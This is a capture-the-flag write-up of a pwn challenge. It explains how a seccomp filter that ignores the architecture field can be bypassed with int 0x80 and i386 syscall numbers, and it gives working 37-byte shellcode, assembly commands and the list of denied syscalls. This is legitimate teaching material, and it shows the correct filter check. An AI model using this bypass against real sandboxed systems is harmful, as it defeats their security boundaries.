# 03 — 64ToWhat (500 pts)

> **Category:** Pwn / shellcode / seccomp
> **Flag:** `shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}`

---

## The challenge description

> "One shellcode to rule them all. The flag is in flag.txt."
>
> Connection: `ncat --ssl-verify host 443`

You are given `main.c`. It prints a banner, maps a page of memory at a fixed
address, asks you for **40 bytes of shellcode**, installs a **seccomp sandbox**,
and then jumps into your shellcode. Make it print `flag.txt`.

---

## What the program actually does (`main.c`)

```c
#define CODE    0x40404000   // fixed address for our shellcode
#define SC_SIZE 0x28         // 40 bytes max

unsigned char *code = mmap((void*)CODE, PAGE,
        PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED, -1, 0);

printf("Shellcode: ");
read(0, code, SC_SIZE);      // read up to 40 bytes from us

sandbox();                    // install seccomp filter
((void(*)(void))code)();      // execute our bytes
```

So we get a small executable buffer at `0x40404000` and full control of its
contents. The only obstacle is `sandbox()`.

---

## The sandbox (seccomp), explained simply

`seccomp` is Linux's "system call firewall". A system call ("syscall") is how a
program asks the kernel to do something privileged: open a file, read data, print
to screen, start a process. The filter is a tiny program that looks at the syscall
**number** and either **ALLOW** or **KILL** the process.

The filter here:

1. Loads `seccomp_data.nr` — the syscall number — and checks: if it is `>= 0x40000000`
   (the x32 ABI marker) → KILL. So the **x32 ABI is blocked**.
2. Then it has a deny-list of specific 64-bit syscall numbers:

| Number | Syscall (x86-64) | Number | Syscall |
|--------|------------------|--------|---------|
| 0 | read | 2 | open |
| 17 | pread64 | 257 | openat |
| 19 | readv | 437 | openat2 |
| 59 | execve | 85 | creat |
| 322 | execveat | … | clone/fork/ptrace/io_uring/… |
| … | … | … | … |

3. Everything else → **ALLOW**.

We obviously need `open` (to open `flag.txt`) and a way to **write** its contents
to stdout. Both `open`/`openat` and `read` are blocked on the 64-bit list.

---

## The big idea (explain it like I'm five)

Here is the trick, and it is the entire challenge:

> Linux on a 64-bit CPU can still run **old 32-bit programs**. When it does, the
> syscall numbers are **different**. For example, 64-bit `open` is number **2**,
> but 32-bit `open` is number **5**. And 32-bit `sendfile` is number **187**.
>
> The filter checks only the **number**, and never checks **which ABI/mode** we
> are in. So if we use the 32-bit numbers, the numbers we send (5 and 187) are
> **not on the deny-list** — the guard waves us through!

This is the flaw: a seccomp filter that matches on `nr` alone without checking
`seccomp_data.arch` confuses the 32-bit and 64-bit syscall tables.

There are two ways to enter 32-bit syscall mode:

- `retf` to segment `0x23` (the classic "retf to 32-bit" technique, hinted at by
  the flag text `r3tf_t0_0x23`), or
- the simpler **`int 0x80`** gate, which from a 64-bit process invokes the i386
  syscall table directly.

We used `int 0x80` — no mode switch needed, and it fits in 37 bytes.

### The two syscalls we need (i386 numbers)

```
open("flag.txt", O_RDONLY)           eax=5,   ebx=filename, ecx=0
sendfile(1, fd, NULL, 0x1000)        eax=187, ebx=1 (stdout), ecx=fd, edx=0, esi=0x1000
```

`sendfile` copies bytes from a file descriptor straight to another one — here from
the opened flag file to stdout. We never need `read`, so the blocked `read` syscall
does not matter.

---

## Step-by-step solution

### Step 1 — Write the shellcode in assembly

`solution/sc.s`:

```asm
.intel_syntax noprefix
.global _start
_start:
    mov ebx, 0x4040401c      ; address of the "flag.txt" string (see step 2)
    xor ecx, ecx             ; O_RDONLY = 0
    push 5
    pop rax                  ; i386 sys_open = 5
    cdq                      ; edx = 0
    int 0x80                 ; fd -> eax
    mov ecx, eax             ; sendfile in_fd = fd
    push 1
    pop rbx                  ; sendfile out_fd = stdout
    mov esi, 0x1000          ; count
    mov al, 187              ; i386 sys_sendfile = 187
    int 0x80                 ; print the flag
    ret
    .asciz "flag.txt"
```

### Step 2 — Compute the string address

The bytes before the string are `5+2+3+1+2+2+3+5+2+2+1 = 28`... in the assembled
version the string sits at `CODE + 0x1c` = `0x4040401c`, which is why `ebx` is
loaded with that constant. (Our standalone `solve.py` computes it from the
instruction lengths so it stays correct if you edit the code.)

### Step 3 — Assemble to raw bytes

```bash
as --64 -o sc.o sc.s
objcopy -O binary -j .text sc.o sc.bin
wc -c sc.bin          # 37 bytes — under the 40-byte limit
xxd -p sc.bin
```

### Step 4 — Test locally

```bash
gcc -o chall main.c
echo 'LOCALFLAG{test123}' > flag.txt
./chall < sc.bin      # prints LOCALFLAG{test123}
```

If the shellcode were blocked, the process would die with `Bad system call`
(SIGSYS); instead it prints the file.

### Step 5 — Send it to the remote instance

```bash
python3 solution/solve.py
```

The script connects over TLS, reads the `Shellcode: ` prompt, sends the 37 bytes,
and prints whatever comes back:

```
shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```

---

## Why it works (the deeper explanation)

A seccomp BPF filter sees a `struct seccomp_data` containing `nr` (syscall number),
`arch` (which ABI), and the arguments. Correct filters check `arch` first, e.g.:

```
if (arch != AUDIT_ARCH_X86_64) KILL;   // reject 32-bit/x32 entirely
```

This filter omitted that check. On x86-64:

- 64-bit syscalls use numbers 0–450-ish from the x86-64 table.
- i386 (compat) syscalls use a different table; `int 0x80` from long mode selects
  it. `open = 5`, `sendfile = 187`.
- x32 syscalls are the 64-bit numbers with bit 30 set (`>= 0x40000000`).

Because the filter only compared `nr` against a list of **64-bit** numbers, the
i386 numbers 5 and 187 sailed through as "unknown → ALLOW". We never used `read`
or `open` by their 64-bit numbers, so none of the deny rules fired.

The flag mentions `retf` to `0x23` because switching the code segment to the 32-bit
one (`0x23`) and then using `int 0x80` is the textbook form of this bypass; our
`int 0x80`-from-64-bit variant reaches the same syscall table and is shorter.

## Common pitfalls

- Writing 64-bit numbers (`open=2`, `sendfile=40`) — those are blocked.
- Using `syscall` instruction with i386 numbers — that uses the 64-bit table.
  You must use `int 0x80`.
- Exceeding 40 bytes; keep the string inline and use `push/pop` for constants.
- Forgetting that `eax` after `open` is the fd — move it to `ecx` before
  clobbering `eax` with 187.

## Files

- `files/main.c` — the vulnerable challenge source
- `solution/sc.s` — the 37-byte shellcode
- `solution/solve.py` — assembles the bytes and talks to the remote instance
